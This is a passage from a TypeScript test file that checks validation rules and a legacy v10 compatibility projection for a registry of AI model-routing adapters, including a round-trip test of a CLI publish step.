    adapters: [{ ...bundledRegistry.adapters[0]!, tier: 'stable' }]
  })).toThrow(/must not declare legacy tier, weight, or modelFamilies/);
  expect(() => validateLegacyRegistry({
    ...structuredClone(bundledRegistry),
    adapters: [{ ...bundledRegistry.adapters[0]!, weight: 1 }]
  })).toThrow(/must not declare legacy tier, weight, or modelFamilies/);

  // Hardcoded model on an active catalog-backed migrated adapter (e.g. darus) or builtin (opencode, freepi) fails.
  for (const id of ['darus', 'opencode', 'freepi']) {
    const hardcoded = {
      ...structuredClone(bundledRegistry),
      adapters: bundledRegistry.adapters.map(adapter => adapter.id === id
        ? { ...adapter, model: id === 'darus' ? 'darus/deepseek-v4.1-flash-1017-FREE' : 'deepseek-v4.1-flash' } : adapter)
    };
    expect(catalogPolicyErrors(hardcoded), id).toEqual([
      expect.objectContaining({ adapterId: id, field: 'model' })
    ]);
    expect(() => validateLegacyRegistry(hardcoded), id).toThrow(new RegExp(`Catalog policy violation \\(${id}\\)`));
  }

  // Fixed-model builtins (livekit, mistral-vibe, perch, zro, tokenharbor, cloudflare) must keep their literal model IDs.
  for (const id of ['livekit', 'mistral-vibe', 'perch']) {
    const missingModel = {
      ...structuredClone(bundledRegistry),
      adapters: bundledRegistry.adapters.map(adapter => adapter.id === id ? { ...adapter, model: undefined } : adapter)
    };
    expect(catalogPolicyErrors(missingModel), id).toEqual([
      expect.objectContaining({ adapterId: id, field: 'model' })
    ]);
    expect(() => validateRegistry(missingModel), id).toThrow();
    expect(() => validateLegacyRegistry(missingModel), id).toThrow();
  }

  // Fixed routes with known below-floor context fail validation, while unscored routes with valid/unknown context pass.
  const lowContextCloudflare = {
    ...structuredClone(bundledRegistry),
    modelScores: [
      ...bundledRegistry.modelScores!,
      {
        family: 'Gemma 4 26B A4B It',
        score: 0,
        context: { tokens: 65536, url: 'https://openrouter.ai/api/v1/models', checkedAt: '2026-12-13' }
      }
    ]
  };
  expect(() => validateRegistry(lowContextCloudflare)).toThrow();
  expect(() => validateLegacyRegistry(lowContextCloudflare)).toThrow();

  // Non-catalog fixed-endpoint declarative:openai adapters (no modelsEndpoint) and inactive adapters remain allowed.
  const fixedDeclarative: Adapter = {
    ...validDeclarative,
    id: 'fixed-promo',
    declarative: { ...validDeclarative.declarative!, modelsEndpoint: undefined, zeroPriceCheck: 'none' }
  };
  expect(catalogPolicyErrors({ ...bundledRegistry, adapters: [fixedDeclarative] })).toEqual([]);
  expect(catalogPolicyErrors({ ...bundledRegistry, adapters: [{ ...validDeclarative, status: 'inactive' }] })).toEqual([]);
});

it('projects --publish-v10 for both released v10 clients and current unified-score readers', async () => {
  const projected = projectV10Compat(publishedCatalogRegistry(bundledRegistry));

  // Legacy v10 schema assertions (what released v10 clients validate):
  // 1. Every adapter has tier ('stable' or 'experimental') with uniform compatibility weights summing to 0.8 and 0.2.
  const stableAdapters = projected.adapters.filter(a => a.tier === 'stable');
  const expAdapters = projected.adapters.filter(a => a.tier === 'experimental');
  const stableWeight = stableAdapters.reduce((sum, a) => sum + a.weight, 0);
  const expWeight = expAdapters.reduce((sum, a) => sum + a.weight, 0);
  expect(stableWeight).toBeCloseTo(0.8, 9);
  expect(expWeight).toBeCloseTo(0.2, 9);
  for (const a of stableAdapters) expect(a.weight).toBeCloseTo(0.8 / stableAdapters.length, 9);
  for (const a of expAdapters) expect(a.weight).toBeCloseTo(0.2 / expAdapters.length, 9);
  expect(projected).not.toHaveProperty('adapterWeights');
  // 2. Legacy modelFamilies records contain only { family, benchmark?, context? } (no score/routeScores/source/aliases/competency).
  for (const row of projected.modelFamilies) {
    expect(Object.keys(row).every(key => ['family', 'benchmark', 'context'].includes(key))).toBe(true);
    expect(row).not.toHaveProperty('score');
    expect(row).not.toHaveProperty('routeScores');
    expect(row).not.toHaveProperty('source');
    expect(row).not.toHaveProperty('aliases');
    expect(row).not.toHaveProperty('competency');
  }
  // 3. Legacy adapter modelFamilies selectors match released v10 expectations.
  expect(projected.adapters.find(a => a.id === 'exaone')?.modelFamilies).toEqual(['K EXAONE']);
  expect(projected.adapters.find(a => a.id === 'runcrate')?.modelFamilies).toEqual(['DeepSeek V4.1 Flash']);
  expect(projected.adapters.find(a => a.id === 'opencode')?.modelFamilies).toEqual(['DeepSeek V4.1 Flash', 'Big Pickle']);
  expect(projected.adapters.find(a => a.id === 'freepi')?.modelFamilies).toEqual(['DeepSeek V4.1 Flash']);
  expect(projected.adapters.find(a => a.id === 'mistral-vibe')?.modelFamilies).toEqual(['GLM 5.3 Flash']);
  expect(projected.adapters.find(a => a.id === 'perch')?.modelFamilies).toEqual(['DeepSeek V4.1 Flash']);
  expect(projected.adapters.find(a => a.id === 'orcarouter')?.modelFamilies).toBe('scored');
  expect(projected.adapters.find(a => a.id === 'cheapllm')).toBeUndefined();
  expect(projected.retired).toContain('cheapllm');
  expect(projected.adapters.find(a => a.id === 'openference')).toBeUndefined();
  expect(projected.retired).toContain('openference');
  expect(projected.adapters.find(a => a.id === 'zro')?.modelFamilies).toBeUndefined();
  expect(projected.adapters.find(a => a.id === 'cloudflare')?.model).toBe('@cf/google/gemma-4-26b-a4b-it');

  // Current clients decode modelScores cleanly and strip legacy tier, weight, modelFamilies, and historical adapterWeights.
  const decoded = validateRegistry(JSON.parse(JSON.stringify(projected)));
  expect(decoded).not.toHaveProperty('modelFamilies');
  expect(decoded).not.toHaveProperty('adapterWeights');
  for (const adapter of decoded.adapters) {
    expect(adapter).not.toHaveProperty('tier');
    expect(adapter).not.toHaveProperty('weight');
    expect(adapter).not.toHaveProperty('modelFamilies');
  }
  // Historical feeds that still include adapterWeights decode cleanly and strip both adapterWeights and adapter.weight.
  const decodedWithOverlay = validateRegistry({ ...JSON.parse(JSON.stringify(projected)), adapterWeights: { opencode: 0.5 } });
  expect(decodedWithOverlay).not.toHaveProperty('adapterWeights');
  for (const adapter of decodedWithOverlay.adapters) expect(adapter).not.toHaveProperty('weight');
  expect(decoded.modelScores?.find(record => record.family === 'K EXAONE')?.score).toBe(1);
  expect(decoded.modelScores?.find(record => record.family === 'Ergo 1.0')?.score).toBe(88.1);
  expect(decoded.modelScores?.find(record => record.family === 'DeepSeek V4 Flash')).toMatchObject({ score: 0, routeScores: { orcarouter: -1 } });

  // CLI --publish-v10 round-trip verification.
  const path = await directory();
  const inPath = join(path, 'in.json');
  const outPath = join(path, 'v10.json');
  await writeFile(inPath, JSON.stringify(bundledRegistry));
  const { execFileSync } = await import('node:child_process');
  execFileSync(process.execPath, ['--import', 'tsx', 'src/registry-publish.ts', inPath, '--publish-v10', outPath], { stdio: 'pipe' });
  const raw = JSON.parse(await readFile(outPath, 'utf8'));
  expect(raw.modelFamilies.every((row: Record<string, unknown>) => !Object.hasOwn(row, 'score') && !Object.hasOwn(row, 'routeScores'))).toBe(true);
  expect(raw.modelScores.some((row: Record<string, unknown>) => row.family === 'DeepSeek V4.1 Flash' && row.score === 100)).toBe(true);
  const validated = validateRegistry(raw);
  expect(validated.adapters.find(a => a.id === 'exaone')?.model).toBeUndefined();
  expect(validated.adapters.find(a => a.id === 'runcrate')?.model).toBeUndefined();
  expect(dispatchGate.run({ automatic: true }, () => catalogModelOrder('exaone', ['k-exaone'], validated))).toEqual(['k-exaone']);
  expect(dispatchGate.run({ automatic: true }, () => catalogModelOrder('numes', ['amazon/ergo-1.0:free'], validated))).toEqual(['amazon/ergo-1.0:free']);

  // Synthesized uniform legacy tier weights pass the frozen 0.9.7 validator on 0.9.7-compatible feeds.
  const v097Subset: Registry = {
    ...bundledRegistry,
    adapters: bundledRegistry.adapters
      .filter(a => ['opencode', 'zro', 'tokenharbor', 'runcrate', 'mistral-vibe', 'livekit', 'beatapi', 'perch', 'numes'].includes(a.id))
      .map(a => ({ ...a, modalities: ['text'] as ('text' | 'image')[] }))
  };
  const v097Projected = projectV10Compat(publishedRegistry(v097Subset));
  expect(() => validate097Registry(JSON.parse(JSON.stringify(v097Projected)))).not.toThrow();

  // A negative score on K EXAONE drops its legacy EXAONE family selector so released v10 clients don't route it.
  const withFailedExaone: Registry = {
    ...structuredClone(bundledRegistry),
    modelScores: (bundledRegistry.modelScores ?? []).map(record => record.family === 'K EXAONE'
      ? { ...record, score: -1 }
      : record)
  };
  const projectedFailed = projectV10Compat(withFailedExaone);
  expect(projectedFailed.adapters.find(a => a.id === 'exaone')?.modelFamilies).toBe('scored');
  const decodedFailed = validateRegistry(JSON.parse(JSON.stringify(projectedFailed)));
  expect(dispatchGate.run({ automatic: true }, () => catalogModelOrder('exaone', ['k-exaone'], decodedFailed))).toEqual([]);
});
